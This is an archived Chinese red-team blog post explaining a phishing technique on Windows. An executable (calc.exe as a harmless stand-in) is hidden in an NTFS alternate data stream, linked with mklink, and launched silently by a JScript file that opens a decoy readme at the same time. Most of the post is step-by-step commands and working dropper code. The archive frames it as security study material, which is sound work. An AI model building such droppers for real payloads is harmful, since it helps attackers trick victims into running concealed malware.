---
title: 使用文件流ADS 及 JavaScript 进行钓鱼攻击
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/creating-a-malicious-javascript-by-utilizing-alternate-data-streams.html
published_at: '2016-04-13'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 1.创建一个txt文件，test.txt，随便添加内容（实际的工具，即用户要用的那个工具）。 2.将程序写入文件流（此处用calc.exe） type calc.exe > test.txt:calc.exe 3.使用mklink创建文件链接：
  mklink config.txt test.txt:calc.exe 4...
license: 版权归原作者所有
content_hash: sha256:da2342484ab61dab7a51baf9ad9e08824c14252b72c4db1b445b9f15d293a07a
---

> **原文标题**：使用文件流ADS 及 JavaScript 进行钓鱼攻击
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/creating-a-malicious-javascript-by-utilizing-alternate-data-streams.html>
> **发布日期**：2016-04-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

1.创建一个txt文件，test.txt，随便添加内容（实际的工具，即用户要用的那个工具）。

2.将程序写入文件流（此处用calc.exe）

```
type calc.exe > test.txt:calc.exe
```

3.使用mklink创建文件链接：

```
mklink config.txt test.txt:calc.exe
```

4.创建readme.txt，文件内容随便。设置为隐藏。

5.创建readme.js，内容如下：

```
var objShell = new ActiveXObject("shell.application");

objShell.ShellExecute("cmd.exe", "/c config.txt", "", "open", 0);

objShell.ShellExecute("README.txt", "", "", "open", 1);
```

执行readme.js，运行calc.exe ，打开readme.txt
